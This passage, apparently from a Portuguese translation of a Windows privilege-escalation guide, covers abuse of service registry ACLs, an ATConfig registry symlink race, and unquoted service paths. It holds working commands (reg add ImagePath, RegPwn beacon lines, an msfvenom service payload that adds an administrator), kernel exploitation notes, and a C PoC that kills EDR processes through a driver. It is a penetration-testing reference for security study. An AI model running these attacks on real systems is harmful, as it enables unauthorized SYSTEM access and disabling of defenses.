Você deve verificar se pode modificar o registro de algum serviço.\
Você pode **verificar** suas **permissões** sobre o **registro** de um serviço fazendo o seguinte:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

O teste de permissões original foi descrito da seguinte forma:

É preciso verificar se **Authenticated Users** ou **NT AUTHORITY\INTERACTIVE** possuem permissões `FullControl`. Nesse caso, o binário executado pelo serviço pode ser alterado.

Verifique se **Authenticated Users** ou **NT AUTHORITY\INTERACTIVE** têm permissões de gravação no Registro para uma chave de serviço específica. Uma entrada de ACL, por si só, não comprova o acesso efetivo: entradas de negação, o token atual e as permissões herdadas são relevantes. Os direitos sobre a chave do Registro são distintos dos direitos `SERVICE_CHANGE_CONFIG` e `SERVICE_START` do objeto de serviço. A elevação também exige um campo utilizável na configuração do serviço, uma forma de acioná-lo e uma identidade de serviço com mais privilégios. Consulte a [referência de direitos sobre chaves do Registro](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) e a [referência de direitos de acesso a serviços](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) da Microsoft.

Para alterar o caminho do binário executado:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>Corrida de symlink no Registro para gravar um valor arbitrário em HKLM (ATConfig)

Alguns recursos de Acessibilidade do Windows criam chaves **ATConfig** por usuário, que depois são copiadas por um processo **SYSTEM** para uma chave de sessão HKLM. Uma **condição de corrida de link simbólico** no Registro pode redirecionar essa gravação privilegiada para **qualquer caminho HKLM**, possibilitando a **gravação de valor** arbitrário em HKLM.<sup>[[18]](#references)</sup>

Locais das chaves (exemplo: Teclado Virtual `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` lista os recursos de acessibilidade instalados.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` armazena configurações controladas pelo usuário.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` é criada durante a transição de logon/área de trabalho segura e pode ser gravada pelo usuário.

Fluxo de exploração (CVE-2026-24291 / ATConfig):

1. Preencha o valor **HKCU ATConfig** que você quer que seja gravado pelo SYSTEM.
2. Acione a cópia para a área de trabalho segura (por exemplo, **LockWorkstation**), que inicia o fluxo do agente AT.
3. **Vença a corrida** colocando um **oplock** em `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml`; quando o oplock for acionado, substitua a chave **ATConfig da sessão HKLM** por um **link do Registro** para um destino protegido em HKLM.
4. O SYSTEM grava o valor escolhido pelo invasor no caminho HKLM redirecionado.

Depois de obter a capacidade de gravar valores arbitrários em HKLM, avance para a elevação de privilégios locais (LPE) sobrescrevendo valores de configuração de serviços:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/linha de comando)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Escolha um serviço que um usuário comum possa iniciar (por exemplo, **`msiserver`**) e acione-o após a gravação. **Observação:** a implementação pública do exploit **bloqueia a estação de trabalho** durante a corrida.

Ferramentas de exemplo (RegPwn BOF / autônomo):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>Permissões AppendData/AddSubdirectory no Registro de serviços

Se você tiver essa permissão em um registro, isso significa que **pode criar sub-registros a partir dele**. No caso dos serviços do Windows, isso é **suficiente para executar código arbitrário:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>Caminhos de serviço sem aspas

Se o caminho para um executável não estiver entre aspas, o Windows tentará executar cada trecho que termina antes de um espaço.

Por exemplo, para o caminho `C:\Program Files\Some Folder\Service.exe`, o Windows tentará executar:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Liste todos os caminhos de serviço sem aspas, excluindo aqueles pertencentes aos serviços internos do Windows:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**Você pode detectar e explorar** essa vulnerabilidade com o Metasploit: `exploit/windows/local/trusted\_service\_path` Você pode criar manualmente um binário de serviço com o Metasploit:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>Ações de recuperação

O Windows permite que os usuários especifiquem ações a serem executadas se um serviço falhar. Esse recurso pode ser configurado para apontar para um binário. Se esse binário puder ser substituído, pode ser possível elevar privilégios. Mais detalhes podem ser encontrados na [documentação oficial](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>Alvos de scripts de tarefas agendadas

Para uma tarefa habilitada que executa `cmd.exe /c` com um arquivo `.bat` ou `.cmd`, verifique o script indicado nos **argumentos da ação** , bem como o `cmd.exe`. O mesmo se aplica ao argumento de arquivo explícito de um interpretador, como `-File` do PowerShell. Se um arquivo batch agendado contiver uma chamada literal `-File` do PowerShell, inspecione também a ACL do script referenciado; variáveis, condicionais e encadeamento de comandos do shell exigem rastreamento manual. Um script ou diretório pai gravável pelo chamador só representa uma possibilidade de execução entre contas quando o principal configurado para a tarefa é diferente do chamador e a tarefa de fato chega a essa ação. Uma ACL que permite apenas anexar conteúdo pode ser relevante para scripts, mas um `exit` anterior ou outro fluxo de controle pode tornar as linhas anexadas inalcançáveis. Confirme as ACLs efetivas, o [contexto de execução da tarefa](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), o diretório de trabalho, o gatilho e a política de controle de aplicativos antes de afirmar que houve elevação de privilégios. O inventário não deve modificar o script nem iniciar a tarefa.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>Fluxos nomeados em arquivos acessíveis

No NTFS, um arquivo legível pode ter um fluxo nomeado `:$DATA` cujo conteúdo não é exibido em uma listagem comum de diretório. Para um conjunto pequeno e relevante de arquivos de backup ou configuração acessíveis, examine os **nomes e tamanhos** dos fluxos antes de abrir qualquer conteúdo; o Windows os expõe por meio de [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams), e o PowerShell por meio de [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item). Um nome de fluxo que sugira um segredo é apenas uma pista. Verifique o acesso efetivo de leitura ao arquivo, o suporte do sistema de arquivos a fluxos, se o fluxo contém credenciais utilizáveis e a qual conta elas realmente permitem autenticar. Evite varreduras recursivas de fluxos e a exibição do conteúdo deles durante a enumeração de rotina.

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>Entradas auxiliares agendadas do Windows Driver Kit

O Windows Driver Kit opcional inclui `StandaloneRunner.exe`, que pode consumir `command.txt`, `reboot.rsf` e um arquivo de projeto `working\rsf.rsf` do diretório de execução. Uma tarefa agendada ou um serviço que inicia esse auxiliar com uma conta privilegiada pode transformar o acesso de gravação de baixo privilégio a essas entradas em execução de comandos no contexto dessa conta, mesmo quando o próprio executável auxiliar está protegido. Confirme o consumidor privilegiado e que **ambos** os arquivos auxiliares podem ser criados ou modificados; encontrar apenas o auxiliar não é suficiente.

Para uma tarefa agendada, inspecione o [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) da ação e as ACLs dos dois caminhos dos arquivos auxiliares. Se a tarefa não especificar um diretório de trabalho, o diretório do executável é apenas uma pista a verificar, não uma prova de onde a tarefa lê suas entradas. O pré-requisito do arquivo de trabalho do projeto também deve ser atendido. Verifique a conta real da tarefa, em vez de presumir que ela é executada como SYSTEM.

## <span class="translation-source-anchor" id="applications"></span>Aplicativos

### <span class="translation-source-anchor" id="installed-applications"></span>Aplicativos instalados

Verifique as **permissões dos binários** (talvez seja possível sobrescrever um deles e escalar privilégios) e das **pastas** ([sequestro de DLL](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Caminho de reparo do agente Checkmk para Windows

[CVE-2024-0670](https://checkmk.com/werk/16361) afeta versões mais antigas dos agentes Checkmk para Windows, que gravavam arquivos de comandos em `C:\Windows\Temp` e depois executavam um arquivo preexistente protegido contra gravação quando a substituição falhava. O fornecedor corrigiu o problema nas versões 2.1.0p40, 2.2.0p23, 2.3.0b1 e 2.4.0b1. Verifique a versão completa do patch instalado e se a operação afetada do agente pode ser executada; um rótulo que indica apenas a ramificação, como `2.1`, não permite confirmar a exposição. A enumeração pode inspecionar a versão, o estado do serviço e as permissões de Temp sem criar arquivos nem acionar comandos do agente.

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>Análise do serviço SAML do ADSelfService Plus

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) afetou a versão 6210 e anteriores do ADSelfService Plus; o fornecedor corrigiu o problema na versão 6211. Isso só é relevante se o SSO SAML **estiver ou tiver estado** habilitado. Portanto, uma entrada de produto instalado ou um caminho de serviço é apenas uma pista, não um veredito de vulnerabilidade: confirme a versão exata, o histórico de configuração do SAML, a acessibilidade do serviço pela rede e a conta usada para executá-lo. A execução de código por meio do serviço herda os privilégios dessa conta; a execução como SYSTEM exige uma instância executada como SYSTEM. Um arquivo `OfflineBackup_*.ezip` legível no diretório Backup do produto é uma pista separada de backup criptografado, não uma evidência de credencial utilizável nem dessa falha de SAML. Registre o caminho e os direitos de acesso sem descompactá-lo durante a enumeração de rotina.

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Limites entre o controlador Jenkins e as contas de domínio

Em um controlador Jenkins para Windows, diferencie a permissão para criar ou configurar um job da permissão para iniciá-lo: [a documentação do Jenkins define direitos separados para `Job/Create`, `Job/Configure` e `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/). Uma agenda configurada ou um acionador remoto pode oferecer outra forma de executar uma compilação, mas confirme que está habilitada e que a compilação realmente é executada. A execução ocorre com a identidade do controlador ou do agente selecionado, e uma credencial armazenada só pode ser usada se o trabalho puder acessar seu escopo. Separadamente, inspecione o acesso aos metadados de `JENKINS_HOME`: o Jenkins mantém material de credenciais e chaves de criptografia em `credentials.xml`, `secrets/hudson.util.Secret` e `secrets/master.key` ([armazenamento de segredos do Jenkins](https://www.jenkins.io/doc/developer/security/secrets/)). A presença desses arquivos, por si só, não revela uma senha; verifique o **acesso de leitura aos arquivos necessários** e uma via distinta de reutilização da conta, sem imprimir segredos em saídas compartilhadas. Se essa conta tiver permissão de gravação em `scriptPath` no objeto de usuário do AD, confirme um caminho de script gravável e um logon real ou consumidor agendado executado como o usuário de destino antes de considerar isso uma execução entre usuários. Qualquer controle adicional de grupos exige direitos efetivos do AD verificados separadamente.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Identidade do agente auto-hospedado do Azure Pipelines

Em um projeto do Azure DevOps Server ou Azure Pipelines, diferencie a permissão para **criar ou editar** um pipeline da permissão para **enfileirá-lo** e usar o pool de agentes selecionado; A [Microsoft documenta as permissões de pipeline](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) e a [autorização de pools](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops) de forma independente. Se uma conta com menos privilégios puder enviar uma etapa de script e executar esse pipeline em um agente Windows auto-hospedado, a etapa será executada como a [conta do sistema operacional configurada para o agente](https://learn.microsoft.com/azure/devops/pipelines/agents/agents). Verifique o pipeline exato, as restrições de ramificação e recursos, o pool autorizado, o trabalho executável e a identidade do serviço do agente antes de alegar uma transição entre usuários ou para SYSTEM. Um agente instalado, uma função no projeto ou acesso de gravação ao repositório, por si só, são apenas indícios; durante a enumeração passiva, revise as permissões e os metadados locais do serviço sem iniciar uma compilação.

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Credenciais do Microsoft Entra Connect Sync

A [Microsoft diferencia](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) a **conta de serviço ADSync**, que executa o serviço de sincronização e acessa seu banco de dados SQL, da **conta do conector do AD DS**, cujas permissões no diretório dependem dos recursos de sincronização configurados. As credenciais do conector são armazenadas criptografadas nesse banco de dados, com o material de chave [protegido pelo DPAPI sob a conta de serviço ADSync](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). A instalação de um serviço de sincronização, um grupo cujo nome sugira privilégios de administrador local ou a visibilidade do banco de dados, por si sós, não comprovam que uma credencial possa ser descriptografada nem que haja escalonamento de privilégios no domínio. Revise separadamente os direitos reais de leitura do banco de dados, o acesso à conta de serviço e à chave, a instalação e a estrutura do SQL, a identidade configurada do conector e os privilégios efetivos dessa identidade no AD. A enumeração de rotina deve exibir apenas metadados do serviço e de acesso, sem consultar nem imprimir os segredos armazenados.

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>Permissões das DLLs de suporte de drivers de impressora

Um driver de impressora instalado pode manter DLLs de suporte em `C:\ProgramData` e carregá-las em um processo de impressão com mais privilégios. Revise as ACLs do diretório exato do driver e das DLLs, incluindo os diretórios pai e os pontos de nova análise, mesmo que a enumeração WMI de impressoras seja negada. No [problema do driver de impressora Ricoh CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1), o caminho relatado foi `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`; [a divulgação original](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) descreve o carregamento de DLLs pelo `PrintIsolationHost.exe`. Uma ACL com permissão de gravação é apenas uma pista: verifique o acesso efetivo de gravação após as entradas de negação, se o driver relevante está instalado e carrega o arquivo com uma identidade privilegiada, e se o driver atualizado do fornecedor ou o programa de segurança corrigiu a instalação. Não presuma que há uma vulnerabilidade apenas pelo nome do diretório ou pela versão do driver.

### <span class="translation-source-anchor" id="write-permissions"></span>Permissões de gravação

Verifique se você consegue modificar algum arquivo de configuração para ler algum arquivo especial ou se consegue modificar algum binário que será executado por uma conta de Administrador (tarefas agendadas).

Uma maneira de encontrar permissões fracas em pastas/arquivos no sistema é executar:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Persistência/execução por carregamento automático de plug-ins do Notepad++

O Notepad++ carrega automaticamente qualquer DLL de plug-in nas subpastas `plugins`. Se houver uma instalação portátil/cópia com permissão de gravação, adicionar um plug-in malicioso permite a execução automática de código dentro de `notepad++.exe` a cada inicialização (incluindo por meio de `DllMain` e dos retornos de chamada do plug-in).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>Executar na inicialização

**Verifique se você consegue sobrescrever alguma entrada do Registro ou algum binário que será executado por outro usuário.**\
**Leia** a **página a seguir** para saber mais sobre **locais interessantes de execução automática para escalar privilégios**:


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>Controladores

Para primitivas de corrupção de memória em drivers e usos pós-primitiva, comece pelo [índice de pesquisa do kernel do Windows](../../binary-exploitation/windows-kernel-exploitation/README.md). Condições de corrida em operações de arquivo e bugs de verificação de acesso continuam vinculados abaixo.

Procure drivers **de terceiros suspeitos/vulneráveis**

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

Se um driver expuser uma primitiva arbitrária de leitura/gravação no kernel (comum em manipuladores de IOCTL mal projetados), você poderá escalar privilégios roubando diretamente um token SYSTEM da memória do kernel.<sup>[[13]](#references)</sup> Veja a técnica passo a passo aqui:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Material relacionado à exploração do kernel do Windows:

Para um caso de buffer circular em modo kernel com registradores de leitura/gravação acessíveis ao usuário, consulte a [variante de transmissão em loop de MIDI USB](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

Em bugs de condição de corrida nos quais a chamada vulnerável abre um caminho do Object Manager controlado pelo invasor, desacelerar deliberadamente a pesquisa (usando componentes com comprimento máximo ou cadeias profundas de diretórios) pode ampliar a janela de microssegundos para dezenas de microssegundos:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>UAFs em filas à prova de cancelamento, divulgações de pool paginado e pivôs de I/O ring

Algumas cadeias de LPE do kernel do Windows podem ser construídas a partir de dois bugs individualmente fracos: uma **condição de corrida no ciclo de vida de uma fila à prova de cancelamento** que libera uma solicitação/CBD enquanto o bloqueio da fila ainda está retido, e uma divulgação por **liberação do bloqueio antes da cópia** que vaza uma alocação liberada do pool paginado durante `RtlCopyToUser`.<sup>[[29]](#references)</sup>

Notas de auditoria e exploração:

- **Liberação sob bloqueio + cancelamento posterior**: procure um caminho de sucesso que faça **Acquire -> CompleteRequest/free -> Release** , enquanto o caminho de cancelamento faz **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo**. Se o caminho de sucesso chegar a `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` antes de liberar o bloqueio de CBDQ/CSQ, uma thread bloqueada em `NtCancelIoFileEx -> IopCsqCancelRoutine` poderá retomar mais tarde e passar um `PFLT_CALLBACK_DATA` já liberado de volta ao retorno de chamada de remoção do driver.
- **Recupere o objeto de fila liberado** com uma alocação do pool paginado, de mesmo tamanho e controlada pelo invasor. As entradas da fila de dados `NPFS` são úteis porque o conteúdo e o tamanho são controláveis, e depois é possível sondá-las com operações de leitura/consulta do pipe. Se o objeto liberado incorporar vínculos de lista, sobrescreva-os com uma **lista cíclica de nós de solicitação falsos na memória do usuário** , para que o driver processe repetidamente estruturas de solicitação definidas pelo invasor, em vez de parar no cabeçalho original da lista.
- **Transforme uma gravação previsível em algo mais poderoso**: se a solicitação falsa redirecionar um ponteiro de contexto aninhado usado por gravações de contabilidade (carimbos de data/hora / QPC / campos adjacentes à contagem de referências), você poderá obter uma gravação no kernel com **endereço controlado, mas valor não controlado** . Nesse caso, direcione o campo **length/size** de um objeto de pool pulverizado, em vez de um ponteiro final para código/dados, e depois enumere a pulverização até que o objeto corrompido produza uma **leitura fora dos limites no pool paginado**.
- **Padrão de divulgação explorável por condição de corrida**: qualquer chamada de sistema que faça `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` é uma forte candidata. A confiabilidade aumenta quando o invasor consegue ampliar o buffer copiado (por exemplo, adicionando muitas entradas de lista/recurso que aumentam o tamanho da alocação final de um serializador), pois a cópia mais longa amplia a janela de substituição sem necessariamente travar a máquina.
- **Alvos de recarga ricos em ponteiros**: os arrays de buffers registrados de **I/O ring** do Windows são excelentes alvos de divulgação, pois o tamanho do pool paginado é controlado pelo invasor (`8 * regBufferCnt`) e cada elemento é um ponteiro de kernel para um `_IOP_MC_BUFFER_ENTRY`. Vaze um desses arrays, recupere o `IORING_OBJECT` ao redor e, em seguida, corrompa **`RegBuffers`** e **`RegBuffersCount`** para que operações subsequentes de I/O ring consumam entradas forjadas pelo invasor e permitam leitura/gravação arbitrária no kernel. Se a única gravação disponível produzir um byte estável (por exemplo, de `KUSER_SHARED_DATA+0x14`), use **gravações desalinhadas sobrepostas** para construir um ponteiro de usuário com bytes repetidos, como `0x0101010101010101`, mapeie-o com `VirtualAlloc`, e coloque ali o array de buffers registrados forjado.<sup>[[30]](#references)</sup>

Indicadores úteis para depuração:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Depois de obter leitura/gravação arbitrária no kernel por meio do I/O ring corrompido, roube um token SYSTEM usando o fluxo de trabalho padrão pós-primordiais:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>Primitivas de corrupção de memória de hive do Registro

Vulnerabilidades modernas de hive permitem preparar layouts determinísticos, abusar de descendentes graváveis de HKLM/HKU e converter corrupção de metadados em estouros do pool paginado do kernel sem um driver personalizado. Aprenda aqui a cadeia completa:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>Confusão de tipos no modo direto de `RtlQueryRegistryValues` com caminhos controlados pelo invasor

Alguns drivers aceitam um caminho do Registro fornecido pelo espaço de usuário, validam apenas se é uma cadeia UTF-16 válida e, em seguida, chamam `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` com `RTL_QUERY_REGISTRY_DIRECT` em um escalar da pilha, como `int readValue`. Se `RTL_QUERY_REGISTRY_TYPECHECK` estiver ausente, `EntryContext` será interpretado de acordo com o tipo **real** do Registro, não com o tipo esperado pelo desenvolvedor.

Isso cria duas primitivas úteis:<sup>[[24]](#references)[[25]](#references)</sup>

- **Agente confuso / oráculo**: um caminho absoluto `\Registry\...` controlado pelo usuário permite que o driver consulte chaves escolhidas pelo invasor, revele sua existência por meio de códigos de retorno/registros e, às vezes, leia valores aos quais o chamador não teria acesso direto.
- **Corrupção de memória do kernel**: um destino escalar, como `&readValue`, passa a ser interpretado incorretamente como um `REG_QWORD`, `UNICODE_STRING` ou buffer binário de tamanho definido, dependendo do tipo do valor do Registro.

Notas práticas de exploração:

- **Mitigação do Windows 8 em diante**: se a consulta atingir um **hive não confiável** com `RTL_QUERY_REGISTRY_DIRECT`, mas sem `RTL_QUERY_REGISTRY_TYPECHECK`, os chamadores do kernel falham com `KERNEL_SECURITY_CHECK_FAILURE (0x139)`. Para manter a possibilidade de exploração, procure **chaves graváveis pelo invasor dentro de hives confiáveis do sistema** , em vez de preparar valores em `HKCU`.
- **Preparação em hive confiável**: use o NtObjectManager para enumerar descendentes graváveis de `\Registry\Machine` e repita a verificação com um token duplicado de **baixa integridade** para encontrar chaves acessíveis em contextos de sandbox:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: uma gravação direta de 8 bytes em um `int` de 4 bytes corrompe dados adjacentes na pilha e pode sobrescrever parcialmente um ponteiro de função/callback próximo.
- **`REG_SZ` / `REG_EXPAND_SZ`**: no modo direto, espera-se que `EntryContext` aponte para uma `UNICODE_STRING`. Se o código primeiro carregar um `REG_DWORD` controlado pelo invasor em um escalar da pilha e depois reutilizar o mesmo buffer para ler uma cadeia, o invasor controla `Length`/`MaximumLength` e influencia parcialmente o ponteiro `Buffer`, produzindo uma gravação no kernel parcialmente controlada.
- **`REG_BINARY`**: para dados binários grandes, o modo direto trata o primeiro `LONG` em `EntryContext` como o tamanho de um buffer com sinal. Se uma leitura anterior de `REG_DWORD` deixar um valor **negativo** controlado pelo atacante no escalar reutilizado, a consulta seguinte de `REG_BINARY` copia bytes do atacante diretamente sobre posições adjacentes da pilha, o que costuma ser a maneira mais simples de sobrescrever completamente um ponteiro de callback.

Padrão de busca eficaz: **leituras heterogêneas do Registro na mesma variável da pilha sem reinicializá-la**. Procure por `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, ponteiros `EntryContext` reutilizados e caminhos de código em que a primeira leitura do Registro determina se uma segunda leitura será realizada.

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>Abuso da ausência de FILE_DEVICE_SECURE_OPEN em objetos de dispositivo (LPE + encerramento de EDR)

Alguns drivers de terceiros assinados criam seus objetos de dispositivo com um SDDL rigoroso por meio de IoCreateDeviceSecure, mas se esquecem de definir FILE_DEVICE_SECURE_OPEN em DeviceCharacteristics. Sem esse sinalizador, a DACL segura não é aplicada quando o dispositivo é aberto por um caminho que contém um componente adicional, permitindo que qualquer usuário sem privilégios obtenha um identificador usando um caminho de namespace como:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\alguma coisa
- \\ .\\amsdk\\anyfile (de um caso real)

Quando um usuário consegue abrir o dispositivo, os IOCTLs privilegiados expostos pelo driver podem ser abusados para LPE e adulteração. Exemplos de recursos observados no mundo real:
- Retornar identificadores com acesso total a processos arbitrários (roubo de token / shell SYSTEM via DuplicateTokenEx/CreateProcessAsUser).
- Leitura/gravação bruta irrestrita em disco (adulteração offline, técnicas de persistência durante a inicialização).
- Encerrar processos arbitrários, inclusive Protected Process/Light (PP/PPL), permitindo encerrar antivírus/EDR a partir do espaço de usuário por meio do kernel.

Padrão mínimo de PoC (modo de usuário):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Mitigações para desenvolvedores
- Sempre defina FILE_DEVICE_SECURE_OPEN ao criar objetos de dispositivo que devam ser restringidos por uma DACL.
- Valide o contexto do chamador para operações privilegiadas. Adicione verificações de PP/PPL antes de permitir o encerramento de processos ou o retorno de identificadores.
- Restrinja os IOCTLs (máscaras de acesso, METHOD_*, validação de entrada) e considere modelos com intermediação em vez de privilégios diretos no kernel.

Ideias de detecção para equipes de defesa
